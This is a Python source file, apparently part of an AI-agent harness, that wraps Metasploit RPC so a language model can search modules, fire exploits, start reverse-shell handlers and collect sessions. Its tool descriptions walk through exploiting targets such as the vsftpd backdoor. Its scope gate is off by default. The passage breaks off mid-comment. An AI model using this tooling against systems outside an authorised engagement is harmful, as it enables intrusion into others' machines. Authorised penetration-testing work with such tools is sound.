import logging
import subprocess
import asyncio
import ipaddress
import os
import json
import re
import secrets
import time as _time
from typing import Any, Literal
from constants import TransportType
from dotenv import load_dotenv

from constants import framework_tool
from pymetasploit3.msfrpc import MsfRpcClient
from utils.handles import format_handle, parse_handle

logger = logging.getLogger(__name__)

# Do not clobber pre-set runtime/test env vars on import (override=False).
load_dotenv(override=False)


def _env_int(name: str, default: int) -> int:
    raw = os.getenv(name)
    if raw is None or not raw.strip():
        return default
    try:
        return int(raw)
    except ValueError:
        logger.warning("invalid integer for %s=%r; using default %d", name, raw, default)
        return default


def _env_float(name: str, default: float) -> float:
    raw = os.getenv(name)
    if raw is None or not raw.strip():
        return default
    try:
        return float(raw)
    except ValueError:
        logger.warning("invalid float for %s=%r; using default %s", name, raw, default)
        return default


def _session_sort_key(sid: Any) -> tuple[int, Any]:
    """Sort numeric session IDs numerically, falling back cleanly for non-ints."""
    try:
        return (0, int(sid))
    except (TypeError, ValueError):
        return (1, str(sid))


def _coerce_option(opt_name: str, opt_val: Any, target_module: Any) -> Any:
    """Coerce JSON-string option values using pymetasploit3 option metadata."""
    if target_module is None or opt_name not in target_module.options:
        return opt_val
    mopt = getattr(target_module, "_moptions", {}).get(opt_name, {})
    opt_type = mopt.get("type", "")
    if opt_type == "bool":
        if isinstance(opt_val, str):
            return opt_val.lower() in ("true", "1", "yes")
        return bool(opt_val)
    if opt_type == "integer":
        try:
            return int(opt_val)
        except (ValueError, TypeError):
            return opt_val
    return opt_val


def _open_msf_log():
    """Open the msfrpcd log file with O_NOFOLLOW (symlink-safe), 0600."""
    flags = os.O_WRONLY | os.O_CREAT | os.O_APPEND | getattr(os, "O_NOFOLLOW", 0)
    for msf_path in (
        "/tmp/msfconsole_mcp.log",
        f"/tmp/msfconsole_mcp-{os.geteuid()}.log",
    ):
        try:
            fd = os.open(msf_path, flags, 0o600)
            return os.fdopen(fd, "ab")
        except OSError:
            continue
    return None


def _is_windows_session(info: dict[str, Any]) -> bool:
    """Best-effort check for Windows cmd.exe shell sessions."""
    haystack = " ".join(
        str(info.get(k, "") or "") for k in ("platform", "desc", "arch", "info")
    ).lower()
    return "windows" in haystack or "cmd.exe" in haystack or "win32" in haystack


MSGRPC_PASSWORD = os.getenv("MSGRPC_PASSWORD", "msfadmin")
MSF_RPC_PORT = _env_int("MSF_RPC_PORT", 55553)
MSF_RPC_HOST = os.getenv("MSF_RPC_HOST", "127.0.0.1")

# How long dispatch_metasploit polls for new sessions after firing the module.
# ssh_login / similar auxiliaries take a few seconds to connect and create
# a session; without polling, the tool returns before the session exists
# and the caller never learns the session ID.
MSF_SESSION_POLL_SECONDS = _env_float("MSF_SESSION_POLL_SECONDS", 60.0)
MSF_SESSION_POLL_INTERVAL = _env_float("MSF_SESSION_POLL_INTERVAL", 2.0)

# Hard cap on how much of a module's 'module.results' output we render into
# the tool's return string.  A wide portscan or large cred dump can be many
# KB; letting that flow straight into the model's context is wasteful and
# noisy.  Truncate with a marker so the caller knows there's more.
MSF_RESULT_RENDER_MAX = _env_int("MSF_RESULT_RENDER_MAX", 2000)

# Bounded read loop for interact_session (shell / meterpreter).
MSF_INTERACT_INITIAL_WAIT = _env_float("MSF_INTERACT_INITIAL_WAIT", 1.5)
MSF_INTERACT_POLL_INTERVAL = _env_float("MSF_INTERACT_POLL_INTERVAL", 0.5)
MSF_INTERACT_MAX_WAIT = _env_float("MSF_INTERACT_MAX_WAIT", 15.0)


def _render_module_result(result):
    """Render the 'result' field from MSF 'module.results' into a short,
    human-readable string.

    The shape varies by module: a bare string ("Login Successful: ..."), a
    single CheckCode hash ({"code":"...","reason":"..."}), or a hash of
    host => result for multi-host auxiliaries.  We JSON-format structured
    data and bound the length.
    """
    if result is None:
        return ""
    if isinstance(result, str):
        rendered = result.strip()
    elif isinstance(result, dict):
        # Common case: {"<host>": {"code":..., "reason":...}, ...} or a single
        # check-code hash like {"code":"vulnerable","reason":"..."}.
        rendered = json.dumps(result, indent=2, default=str, sort_keys=True)
    elif isinstance(result, (list, tuple)):
        rendered = json.dumps(list(result), indent=2, default=str)
    else:
        rendered = str(result)
    if len(rendered) > MSF_RESULT_RENDER_MAX:
        rendered = rendered[:MSF_RESULT_RENDER_MAX] + "\n...[truncated]"
    return rendered


class MetasploitClient:
    _shared: "MetasploitClient | None" = None

    def __init__(self, mcp_path="msfrpcd"):
        self.mcp_path = mcp_path

    @classmethod
    def get_instance(cls) -> "MetasploitClient":
        """Return the shared client so bootstrap and in-process tool launches
        bind to the SAME msfconsole handle."""
        if cls._shared is None:
            cls._shared = cls()
        return cls._shared

    async def _ensure_running(self) -> bool:
        """Ensure a live msgrpc RPC connection exists, lazily starting one if needed.

        Returns False (and explains why) instead of silently returning None,
        which upstream used to report as 'Success'.
        """
        if not hasattr(self, 'client') or self.client is None:
            logger.info("No MSF RPC client on this instance; attempting lazy start")
            await self.start_mcp()
            # start_mcp returns a Process or None (None when it reused an
            # already-running msfconsole, or on failure); success is signalled
            # by the client actually being populated, not by the return value.
            if not getattr(self, 'client', None):
                logger.warning(
                    "Metasploit RPC could not be started (msfrpcd may not be "
                    "running or failed to bind)."
                )
                return False
        return True

    async def _wait_for_port(self, host=MSF_RPC_HOST, port=MSF_RPC_PORT,
                             timeout=90, interval=2):
        """Poll until the msfrpcd TCP port accepts a connection.

        msfrpcd can take 30-60+ seconds to boot and build the module cache
        (especially on first run).  Connecting before the port is open
        causes MsfRpcClient.login() to fail with an auth/connection error
        that the 3-try retry in post_request cannot out-wait.  This poller
        gives the RPC server time to come up before we attempt
        authentication.
        """
        import socket as _socket

        def _probe() -> bool:
            try:
                with _socket.create_connection((host, port), timeout=2):
                    return True
            except (ConnectionRefusedError, OSError, _socket.timeout):
                return False

        deadline = _time.time() + timeout
        while _time.time() < deadline:
            if await asyncio.to_thread(_probe):
                return True
            await asyncio.sleep(interval)
        return False

    async def _kill_orphan_msfrpcd(self) -> bool:
        """Kill an already-running msfrpcd owned by the current uid.

        Scoped with ``-u <euid>`` so orphan recovery never signals another
        user's daemon. Returns True if a process was found and signalled.
        """
        try:
            proc = await asyncio.create_subprocess_exec(
                "pkill", "-u", str(os.geteuid()), "-f", "[m]sfrpcd",
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
            )
            await proc.communicate()
            killed = proc.returncode == 0
            if killed:
                logger.info("killed orphan msfrpcd; waiting for port to clear")
                # Give the OS a moment to release the TCP port.
                await asyncio.sleep(2)
            return killed
        except Exception:
            logger.debug("failed to kill orphan msfrpcd", exc_info=True)
            return False

    async def start_mcp(self):
        """
        Start the Metasploit RPC daemon (msfrpcd) and connect to it.

        Launches msfrpcd with a fresh rotated credential and binding
        options, then polls until the RPC port is accepting connections
        before creating the MsfRpcClient.

        Orphan recovery: if msfrpcd is already running but auth fails
        (the daemon was spawned by a previous harness instance with a
        different rotated token, or a stale daemon from a crash), we
        kill the orphan and relaunch fresh instead of failing silently.
        """
        return await self._start_mcp_attempt(allow_recover=True)

    async def _start_mcp_attempt(self, allow_recover: bool = True):
        user = "msfadmin"
        host = MSF_RPC_HOST
        port = MSF_RPC_PORT
        try:
            # Check if msfrpcd is already running (scoped to current uid) so
            # we don't spawn a duplicate or touch another user's daemon.
            proc = await asyncio.create_subprocess_exec(
                "pgrep", "-u", str(os.geteuid()), "-f", "[m]sfrpcd",
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
            )
            stdout, _ = await proc.communicate()

            launched_process = None
            if not stdout:
                logger.info("msfrpcd is not running; launching it")
                pwd = secrets.token_hex(16)
                self._rpc_password = pwd
                msf_log = _open_msf_log()
                if msf_log is None:
                    msf_log = asyncio.subprocess.DEVNULL
                    logger.warning(
                        "/tmp/msfconsole_mcp*.log unwritable/unsafe; msfrpcd stdout -> DEVNULL"
                    )
                # -f keeps the daemon in the foreground so bootstrap can reap it.
                launched_process = await asyncio.create_subprocess_exec(
                    self.mcp_path,
                    "-f",
                    "-U", user,
                    "-P", pwd,
                    "-S",
                    "-a", host,
                    "-p", str(port),
                    stdin=asyncio.subprocess.DEVNULL,
                    stdout=msf_log,
                    stderr=asyncio.subprocess.STDOUT,
                    start_new_session=True,
                )
                self._msf_log_fd = msf_log if hasattr(msf_log, "close") else None
            else:
                logger.info("msfrpcd already running; connecting to it")
                pwd = getattr(self, "_rpc_password", None) or MSGRPC_PASSWORD

            ready = await self._wait_for_port(host=host, port=port)
            if not ready:
                logger.warning(
                    "msfrpcd did not come up on %s:%s within the timeout.", host, port
                )
                self.client = None
                return launched_process

            try:
                self.client = await asyncio.to_thread(
                    MsfRpcClient,
                    password=pwd, port=port, server=host, username=user,
                )
            except Exception as auth_exc:
                if not allow_recover:
                    raise
                logger.warning(
                    "MSF RPC auth failed against already-running msfrpcd: %s; "
                    "attempting orphan recovery",
                    auth_exc,
                )
                killed = await self._kill_orphan_msfrpcd()
                if not killed:
                    logger.warning("could not kill orphan msfrpcd; giving up")
                    self.client = None
                    return None
                return await self._start_mcp_attempt(allow_recover=False)
            return launched_process
        except Exception:
            logger.debug("swallowed exception in _start_mcp_attempt", exc_info=True)
            return None

    # This one goes through the Brain's logic
    @framework_tool(
        "Look up Metasploit modules by type and name. Use this to find "
        "exploits, auxiliaries, payloads, and post-exploitation modules "
        "matching a known vulnerability or service (e.g. vsftpd backdoor, "
        "ssh_login, samba usermap_script). Returns a JSON list of objects, "
        "each with a 'module_path' field AND a 'category' field. The "
        "'category' is one of 'exploit', 'auxiliary', or 'post' and tells "
        "dispatch_metasploit which execution path to use. Copy BOTH fields "
        "verbatim from a single result row when calling dispatch_metasploit. "
        "Do not abbreviate or shorten the path.",
        transport=TransportType.BRAIN_DISPATCH,
    )
    async def index_modules(
        self,
        module_type: str | None = None,
        module_name: str | None = None,
        limit: int = 15,
    ):
        """
        Search for a Metasploit module by type and name.

        Args:
            module_type: Optional module type filter (exploit, auxiliary, payload, post).
            module_name: Module name or keyword to search for (e.g. 'ssh', 'vsftpd').
            limit: Maximum number of results to return (default 15). Caps
                   result size so the secretary model's context isn't flooded
                   with 50+ matches, which causes it to abbreviate paths.
        """
        if not await self._ensure_running():
            return None

        try:
            query = ""
            if module_type and module_name:
                query = f"type:{module_type} name:{module_name}"
            elif module_type:
                query = f"type:{module_type}"
            elif module_name:
                query = module_name
            else:
                return "Please provide either a module_type or a module_name to search."

            results = await asyncio.to_thread(self.client.modules.search, query)

            if not results:
                return f"No modules found matching query: {query}"

            # Build a structured list with a clearly-labeled module_path
            # field. Returning JSON (instead of formatted text like
            # "path (type) — name") makes it much harder for the secretary
            # model to abbreviate or mangle the path when it passes it to
            # dispatch_metasploit. The model copies a labeled JSON value far more
            # reliably than it parses and re-types a formatted string.
            #
            # MSF RPC module.search returns results in variable formats
            # depending on the Metasploit version and RPC client:
            #   Format A: {"modules": [{"fullname": "type/name", "name": "Title", ...}]}
            #   Format B: {"exploit": [{"fullname": "exploit/...", ...}], "auxiliary": [...]}
            #   Format C: [{"fullname": "type/name", ...}]
            # The 'fullname' key holds the full module path (e.g.
            # 'exploit/unix/ftp/vsftpd_234_backdoor') and is the ONLY
            # reliable source for the path. The 'name' key holds the
            # human-readable TITLE (e.g. 'VSFTPD 2.3.4 Backdoor Command
            # Execution') and must NOT be used as a module_path — it will
            # cause dispatch_metasploit to fail with "invalid module_path".
            structured = []

            def _extract_module(mod, fallback_type="?"):
                """Extract module_path, type, and display name from a search result dict.

                Tries keys in priority order: fullname (the real path),
                module_name, refname, path. Falls back to reconstructing
                type/shortname when no path-like key is found. Never uses
                the human-readable 'name'/'description' as a module_path.
                """
                if isinstance(mod, dict):
                    # fullname is the authoritative full path in MSF RPC.
                    path = mod.get('fullname')
                    if path and '/' in path:
                        return {
                            "module_path": path,
                            "category": path.split('/')[0],
                            "name": mod.get('name', mod.get('description', path)),
                        }
                    # module_name / refname may hold the short path (after type/).
                    for key in ('module_name', 'refname', 'path'):
                        val = mod.get(key)
                        if val and '/' in val:
                            # Looks like a module path segment — reconstruct.
                            full = f"{mod.get('type', fallback_type)}/{val}"
                            return {
                                "module_path": full,
                                "category": mod.get('type', fallback_type),
                                "name": mod.get('name', mod.get('description', full)),
                            }
                    # Last resort: if 'name' looks like a path (contains /),
                    # use it. Otherwise reconstruct from type + whatever we have.
                    raw_name = mod.get('name', '')
                    if raw_name and '/' in raw_name:
                        full = f"{mod.get('type', fallback_type)}/{raw_name}" if not raw_name.startswith(fallback_type) else raw_name
                        return {
                            "module_path": full,
                            "category": mod.get('type', fallback_type),
                            "name": mod.get('description', full),
                        }
                    # Give up — return what we have and flag it for the caller.
                    return {
                        "module_path": f"{fallback_type}/{raw_name or 'unknown'}",
                        "category": mod.get('type', fallback_type),
                        "name": mod.get('name', mod.get('description', 'unknown')),
                    }
                elif hasattr(mod, 'name') and hasattr(mod, 'type'):
                    return {
                        "module_path": getattr(mod, 'fullname', None) or getattr(mod, 'name', '?'),
                        "category": getattr(mod, 'type', '?'),
                        "name": getattr(mod, 'name', '?'),
                    }
                else:
                    return {
                        "module_path": str(mod),
                        "category": fallback_type,
                        "name": str(mod),
                    }

            # Unwrap the {"modules": [...]} envelope if present.
            # MSF RPC sometimes wraps results this way; treat "modules" as
            # a list, not as a module type name.
            if isinstance(results, dict) and 'modules' in results and isinstance(results['modules'], list):
                mod_list = results['modules']
                for mod in mod_list:
                    structured.append(_extract_module(mod))
            elif isinstance(results, dict):
                for mod_type, mod_list in results.items():
                    if not isinstance(mod_list, list):
                        mod_list = [mod_list]
                    for mod in mod_list:
                        structured.append(_extract_module(mod, fallback_type=mod_type))
            elif isinstance(results, list):
                for mod in results:
                    structured.append(_extract_module(mod))
            else:
                return str(results)

            # Cap the result count so the model's context window isn't
            # overwhelmed by a long list (which causes abbreviation/truncation).
            max_results = int(limit) if limit else 15
            total = len(structured)
            if total > max_results:
                structured = structured[:max_results]

            if not structured:
                return f"No modules found matching query: {query}"

            return {
                "query": query,
                "total_matches": total,
                "returned": len(structured),
                "modules": structured,
                "note": "Use the 'module_path' value verbatim as the module_path argument to dispatch_metasploit, and copy the 'category' field alongside it. Do not abbreviate.",
            }
        except Exception as e:
            logger.debug("swallowed exception in index_modules", exc_info=True)
            return {"status": "Failed", "error": f"MSF module search error: {e}"}

    # This one is tagged to use the direct RPC path
    @framework_tool(
        "Execute any Metasploit module — exploit, auxiliary, or post — "
        "against a target. This is the single entry point for all MSF module "
        "execution; pick the 'category' field returned by index_modules "
        "(one of 'exploit', 'auxiliary', 'post') and pass it VERBATIM alongside "
        "the module_path. Examples:\n"
        "  - exploit (vsftpd_234_backdoor): category='exploit', "
        "    options={RHOSTS: '...', PAYLOAD: 'cmd/unix/interact'}\n"
        "    (interact-class backdoor: no LHOST/LPORT, start_handler=False)\n"
        "  - auxiliary (ssh_login): category='auxiliary', "
        "    options={RHOSTS: '...', USERNAME: '...', PASSWORD: '...'}\n"
        "  - post (gather enum_info): category='post', "
        "    options={SESSION: <int>, ...}\n\n"
        "For exploit modules using a reverse or bind payload, pass "
        "start_handler=True to start a separate persistent exploit/multi/handler "
        "listener first (required over msfrpcd because the exploit module's "
        "implicit handler does not reliably bind). Pass start_handler=False "
        "(the default) for auxiliaries, login scanners, post modules, and "
        "exploits that handle their own connection (e.g. vsftpd_234_backdoor).\n\n"
        "After execution, polls for new sessions and returns their 'msf:' "
        "handles. The module_path MUST be the exact value returned by "
        "index_modules's module_path field — do not abbreviate, shorten, or "
        "paraphrase it. Use cmd/unix/* or cmd/linux/* shell payloads; "
        "meterpreter payloads may work on some setups but are less reliable "
        "through this pymetasploit3 RPC client.",
        transport=TransportType.MCP_RPC,
        untrusted_target=True,
    )
    async def dispatch_metasploit(
        self,
        module_path: str,
        category: Literal["exploit", "auxiliary", "post"],
        options: dict[str, Any],
        start_handler: bool = False,
    ):
        """
        Dispatch any Metasploit module to the right execution path based on
        its category. Single entry point; the underlying execution logic
        branches internally.

        Args:
            module_path: Full MSF module path, e.g. 'exploit/unix/ftp/vsftpd_234_backdoor'.
            category: One of 'exploit', 'auxiliary', 'post'. MUST match the
                prefix of module_path (e.g. 'exploit' for 'exploit/.../foo').
                Copy this verbatim from index_modules's category field.
            options: Dict of option name -> value (RHOSTS, USERNAME, PAYLOAD,
                LHOST, LPORT, SESSION, etc.). PAYLOAD is required for exploit
                modules; SESSION is required for post modules.
            start_handler: Only used when category='exploit'. If True, start a
                SEPARATE persistent exploit/multi/handler job before firing
                the module (required for reverse/bind payloads over msfrpcd).
        """
        # Scope gate (operator-armed from the Tool REPL; no-op when disarmed).
        # dispatch_metasploit is the ONLY target-bearing entry point: every
        # exploit/auxiliary launch must carry a gate-confirmed target.
        # Post modules run inside an existing (already-gated) session, so
        # SESSION-only options are exempt from the missing-target refusal.
        # 2026-09-19 gap: this dispatch shipped without any gate check.
        from utils.scope_gate import check_scan, is_armed, ScopeGateError
        if is_armed():
            _opts = options if isinstance(options, dict) else {}
            _targets = [
                str(_opts.get(_k))
                for _k in ("RHOSTS", "RHOST", "RHOST6", "rhosts", "rhost")
                if _opts.get(_k)
            ]
            if category in ("exploit", "auxiliary") and not _targets:
                raise ScopeGateError(
                    "scope gate: no RHOST/RHOSTS option on a target-bearing "
                    f"{category} dispatch; the armed gate cannot verify the "
                    "target and refuses. Pass RHOSTS explicitly, or run "
                    "'scope off' for lab mode."
                )
            for _t in _targets:
                _ok, _reason = check_scan(_t)
                if not _ok:
                    raise ScopeGateError(f"scope gate: {_reason}")

        # Validate category matches the module_path prefix. Catches model
        # confusion (passing an auxiliary module with category='exploit')
        # BEFORE we waste 30s polling for sessions that will never appear.
        # Return a structured error dict (not a string) so the executor
        # surfaces this as status=Failed — the secretary then narrates it
        # correctly instead of treating it as a successful execution.
        # Validate module_path shape and category match up front so malformed
        # paths return a structured Failed envelope instead of a bare string.
        if not isinstance(module_path, str) or "/" not in module_path:
            return {
                "status": "Failed",
                "error": (
                    f"Invalid module_path {module_path!r}. Expected 'type/name', "
                    "e.g. 'auxiliary/scanner/ssh/ssh_login'."
                ),
            }
        inferred = module_path.split("/", 1)[0]
        if inferred != category:
            return {
                "status": "Failed",
                "error": (
                    f"Category mismatch: module_path '{module_path}' starts "
                    f"with '{inferred}' but category='{category}' was passed. "
                    f"These must agree (an exploit/... module requires "
                    f"category='exploit', etc.). Copy the 'module_path' and "
                    f"'category' fields together from the same index_modules "
                    f"result row."
                ),
            }

        # Post modules need an existing session id. Validate up front so we
        # don't waste a 30s poll on a guaranteed-empty session list.
        if category == "post":
            session_id = options.get("SESSION") if isinstance(options, dict) else None
            if session_id is None or session_id == "":
                return {
                    "status": "Failed",
                    "error": (
                        "category='post' requires a 'SESSION' option (the numeric "
                        "id of an existing Metasploit session returned by a prior "
                        "exploit or auxiliary dispatch). Call list_sessions to see "
                        "active session ids; pass the integer as a string, e.g. "
                        "options={'SESSION': '1'}."
                    ),
                }

        # Delegate to the existing implementation. The category is used by
        # the impl for category-specific guards (PAYLOAD validation for
        # exploit, AutoCheck defaults, etc.); passing it through keeps the
        # internal logic untouched.
        return await self._execute_module_impl(
            module_path=module_path,
            options=options,
            start_handler=start_handler,
            category=category,
        )

    async def _start_handler_job(self, payload_name: str, lhost, lport):
        """Start a standalone persistent ``exploit/multi/handler`` job for an
        already-chosen reverse/bind payload.

        Shared by ``_execute_module_impl`` (``start_handler=True`` on an
        exploit dispatch) and the msfvenom lane
        (``payloads/msfvenom_tools.py:generate_payload`` with
        ``start_handler=True``) so the bind/listen semantics — load handler
        module, load payload module, set LHOST/LPORT, execute, settle —
        live in exactly one place.  The caller resolves LHOST/LPORT from its
        own context (MSF options dict / PayloadModule defaults / the
        generate call) before invoking.

        Returns ``(job_id, None)`` on success, ``(None, error_string)`` on
        failure.  A handler that won't start is not fatal to the exploit
        itself, but for reverse payloads it usually means no session will
        form — the caller surfaces the error rather than silently proceeding
        to the 30s poll with no listener.
        """
        try:
            # Use the direct RPC path instead of pymetasploit3's
            # module.execute(payload=PayloadModule).  The PayloadModule path
            # serializes meterpreter's AutoLoadExtensions as a non-scalar
            # (list/dict), and MSF rejects the launch with "Invalid module
            # option value for AutoLoadExtensions: must be a scalar".
            # Passing PAYLOAD as a string in the runopts dict lets MSF resolve
            # the payload's options itself — no non-scalar serialization.
            from pymetasploit3.msfrpc import MsfRpcMethod
            handler_runopts = {"PAYLOAD": payload_name, "LHOST": lhost, "LPORT": lport}
            handler_result = await asyncio.to_thread(
                self.client.call,
                MsfRpcMethod.ModuleExecute,
                ["exploit", "multi/handler", handler_runopts],
            )
            handler_job = (
                handler_result.get("job_id")
                if isinstance(handler_result, dict)
                else handler_result
            )
            if handler_job is None:
                return None, (
                    "Failed to start exploit/multi/handler (MSF returned "
                    f"no job_id for {payload_name} LHOST={lhost} LPORT={lport}). "
                    "The port may already be bound by another handler, or the "
                    "payload/LHOST/LPORT are invalid."
                )
            # Give the listener a moment to bind before the payload fires,
            # so the callback never arrives ahead of the bind.
            await asyncio.sleep(1.0)
            return handler_job, None
        except Exception as e:  # noqa: BLE001 - surface, never mask
            return None, (
                f"Failed to start exploit/multi/handler for "
                f"{payload_name} on {lhost}:{lport}: {e}. The listener "
                "could not bind (port in use?) or the payload is invalid."
            )

    async def _execute_module_impl(
        self,
        module_path: str,
        options: dict[str, Any],
        start_handler: bool,
        category: str,
    ):
        """Internal implementation backing dispatch_metasploit. Not a
        @framework_tool — call directly only when category is already known
        and validated (dispatch_metasploit does that)."""
        if not await self._ensure_running():
            return None

        try:
            # Record sessions that exist BEFORE execution so we can detect
            # new ones created by this module run.
            before = set((await asyncio.to_thread(lambda: self.client.sessions.list)).keys())

            # pymetasploit3 ModuleManager has use(mtype, mname), not load().
            # Split 'auxiliary/scanner/ssh/ssh_login' into type='auxiliary'
            # and name='scanner/ssh/ssh_login'.
            parts = module_path.split("/", 1)
            if len(parts) != 2:
                return f"Invalid module_path '{module_path}'. Expected 'type/name', e.g. 'auxiliary/scanner/ssh/ssh_login'."
            mtype, mname = parts[0], parts[1]
            # Belt-and-suspenders: the public entry already validated this,
            # but if anything else calls us directly (tests, the API gateway)
            # we still want the guard.
            if mtype != category:
                return (
                    f"Internal category mismatch: module_path='{module_path}' "
                    f"has type '{mtype}' but caller passed category='{category}'."
                )
            if start_handler and module_path == "exploit/multi/handler":
                return (
                    "start_handler=True cannot be combined with "
                    "'exploit/multi/handler' (it would start a second listener "
                    "on the same port). Call with start_handler=False."
                )
            module = await asyncio.to_thread(self.client.modules.use, mtype, mname)

            # Type coercion delegated to module-level _coerce_option helper.
            _coerce = _coerce_option

            # CRITICAL: pymetasploit3 exploit modules do NOT accept PAYLOAD,
            # LHOST, or LPORT as regular datastore options (module['PAYLOAD']
            # raises KeyError).  These are payload-level options that must be
            # set on a PayloadModule object and passed to execute().  Worse,
            # calling execute() with no payload kwarg sets
            # DisablePayloadHandler=True — the exploit fires but never listens
            # for the reverse shell, so no session is ever created.
            #
            # The fix: if PAYLOAD is in the options, load it as a
            # PayloadModule, set LHOST/LPORT/etc. on it, and pass the
            # PayloadModule to execute().  pymetasploit3's execute() merges
            # the payload's runoptions (LHOST, LPORT, etc.) into the final
            # RPC call — this is the ONLY way those values reach MSF.
            opts = dict(options)  # copy so we don't mutate the caller's dict
            payload_name = opts.pop("PAYLOAD", None)


            # PAYLOAD format hygiene: the secretary model occasionally
            # hallucinates an MSF-internal 'payload/' prefix (e.g.
            # 'payload/cmd/unix/reverse_awk') because module listings
            # sometimes render payloads that way. MSF itself wants the bare
            # fullname; 'payload/x' is never a valid payload name, so
            # stripping exactly one leading 'payload/' is a lossless fix.
            if isinstance(payload_name, str):
                cleaned = payload_name.strip()
                if cleaned.lower().startswith("payload/"):
                    fixed = cleaned[len("payload/"):]
                    logger.info(
                        "Stripped hallucinated 'payload/' prefix from PAYLOAD: %r -> %r",
                        payload_name, fixed,
                    )
                    payload_name = fixed

            # Interact-class exploit guard. Some exploits deliver NO payload
            # at all: the trigger makes the TARGET spawn an inline service
            # (e.g. vsftpd_234_backdoor binds a root shell on target port
            # 6200 after the ':)' username) and the module itself connects
            # to that port to interact (payload class cmd_interact,
            # connection type 'find'). Passing any custom reverse/bind
            # payload is incompatible, and omitting PAYLOAD entirely makes
            # execute() set DisablePayloadHandler=True — which kills the
            # module's own connect-to-6200 step. The ONLY working invocation
            # is PAYLOAD='cmd/unix/interact' with start_handler=False.
            INTERACT_FORCE_MODULES = {
                "exploit/unix/ftp/vsftpd_234_backdoor",
            }
            if mtype == "exploit" and module_path in INTERACT_FORCE_MODULES:
                if payload_name != "cmd/unix/interact":
                    old = payload_name if payload_name else "(none)"
                    payload_name = "cmd/unix/interact"
                    logger.info(
                        "Interact-class module guard: '%s' forcing PAYLOAD %r -> 'cmd/unix/interact'",
                        module_path, old,
                    )
                for dropped in ("LHOST", "LPORT", "ListenerBindAddress", "ListenerBindPort"):
                    if dropped in opts:
                        opts.pop(dropped)
                        logger.info(
                            "Interact-class module guard: dropped '%s' from options for '%s'",
                            dropped, module_path,
                        )

            # Route-affinity guard for reverse/bind callbacks. NON-FATAL.
            if mtype == "exploit":
                _CB_KEYS = ("LHOST", "SRVHOST", "ListenerBindAddress")
                cb_ip = next((opts[k] for k in _CB_KEYS if opts.get(k)), None)
                rhost = opts.get("RHOSTS") or opts.get("RHOST")
                if cb_ip and rhost and not str(cb_ip).startswith("127."):
                    def _check_route_affinity():
                        _probe = subprocess.run(
                            ["ip", "route", "get", str(rhost).split("/")[0]],
                            capture_output=True, text=True, timeout=5,
                        )
                        toks = _probe.stdout.split()
                        iface = toks[toks.index("dev") + 1] if "dev" in toks else None
                        if not iface:
                            return
                        _addr = subprocess.run(
                            ["ip", "-4", "-o", "addr", "show", "dev", iface],
                            capture_output=True, text=True, timeout=5,
                        ).stdout
                        iface_ips = [
                            line.split()[3].split("/")[0]
                            for line in _addr.splitlines()
                            if len(line.split()) >= 4
                        ]
                        if iface_ips and str(cb_ip) not in iface_ips:
                            cgnat = ""
                            try:
                                if ipaddress.ip_address(str(cb_ip)) in ipaddress.ip_network("100.64.0.0/10"):
                                    cgnat = (
                                        " (inside 100.64.0.0/10 CGNAT range "
                                        "- a tailnet address; unreachable "
                                        "from targets that are not tailnet nodes)"
                                    )
                            except ValueError:
                                pass
                            logger.warning(
                                "Route-affinity WARNING: callback address %s%s is NOT "
                                "an IP of interface '%s' (own IPs: %s) toward %s. "
                                "Prefer %s for LHOST, or use a bind payload.",
                                cb_ip, cgnat, iface, iface_ips, rhost, iface_ips[0],
                            )

                    try:
                        await asyncio.to_thread(_check_route_affinity)
                    except Exception:
                        logger.debug(
                            "swallowed exception in _execute_module_impl route-affinity check",
                            exc_info=True,
                        )

            for framework_only in ("start_handler",):
                if framework_only in opts:
                    val = opts.pop(framework_only)
                    logger.info(
                        "Stripped framework-only key '%s' from options dict (value=%r)",
                        framework_only, val,
                    )

            # Validate the requested PAYLOAD against the module's compatible
            # payloads before launching (exempt cmd_interact modules where
            # msfrpc's compatible_payloads omits cmd/unix/interact).
            if mtype == "exploit" and payload_name and module_path not in INTERACT_FORCE_MODULES:
                try:
                    compatible = await asyncio.to_thread(lambda: list(module.payloads))
                except Exception:
                    logger.debug(
                        "failed to fetch compatible payloads for %s", module_path,
                        exc_info=True,
                    )
                    compatible = []
                if compatible and payload_name not in compatible:
                    # Group compatible payloads by stager family so the error
                    # message steers toward payloads that actually work with
                    # this module's arch/platform/stager — not just cmd/unix/*
                    # (which is the vsftpd backdoor guidance and wrong for
                    # ARCH_CMD + Platform linux modules like freepbx that
                    # need cmd/linux/http/* stagers).
                    cmd_unix = [p for p in compatible if p.startswith("cmd/unix/")]
                    cmd_linux_http = [p for p in compatible if p.startswith("cmd/linux/http/")]
                    cmd_linux_ftp = [p for p in compatible if p.startswith("cmd/linux/ftp/")]
                    generic = [p for p in compatible if p.startswith("generic/")]
                    meterp = [p for p in compatible if "meterpreter" in p]
                    non_meterp = [p for p in compatible if "meterpreter" not in p]
                    # Prefer non-meterpreter shell payloads from the most
                    # relevant stager family; fall back to whatever exists.
                    suggestions = (cmd_linux_http or cmd_linux_ftp or
                                   cmd_unix or generic or non_meterp or compatible)
                    return (
                        f"PAYLOAD '{payload_name}' is not compatible with "
                        f"'{module_path}' (its compatible payloads do not include "
                        f"it). MSF would reject the launch (job_id=null). "
                        f"Compatible payloads by family:\n"
                        f"  cmd/linux/http: {cmd_linux_http[:6]}\n"
                        f"  cmd/linux/ftp:  {cmd_linux_ftp[:6]}\n"
                        f"  cmd/unix:       {cmd_unix[:6]}\n"
                        f"  generic:        {generic[:6]}\n"
                        f"  meterpreter:    {len(meterp)} listed ({meterp[:3]})\n"
                        f"Try one of: {suggestions[:8]}"
                    )

            # Set non-payload options on the module datastore first.
            # Check against module.options (the list of valid option names),
            # NOT `option in module` — __contains__ checks _runopts which is
            # the runtime datastore and may not contain options that haven't
            # been set yet, causing valid options like RHOSTS to be skipped.
            for option, value in opts.items():
                if option in module.options:
                    coerced = _coerce(option, value, module)
                    module[option] = coerced

            # CRITICAL: For exploit modules with a reverse payload, set
            # ExitOnSession=false so the handler job stays alive after the
            # first session connects.  The MSF default (ExitOnSession=true)
            # causes the handler to exit the instant a session is created;
            # for staged payloads (e.g. windows/meterpreter/reverse_tcp) the
            # stage transfer is still in flight when the handler dies, so the
            # TCP connection drops and the session closes within ~1 second.
            # The caller can still override this by passing ExitOnSession in
            # options, but the safe default is false.
            if mtype == "exploit" and payload_name and "ExitOnSession" in module.options:
                if "ExitOnSession" not in opts:
                    module["ExitOnSession"] = False
                # If the caller explicitly passed it, _coerce already set it
                # in the loop above.

            # Harness defaults for exploit modules: skip the exploitability
            # check (AutoCheck=false) and force execution even when the check
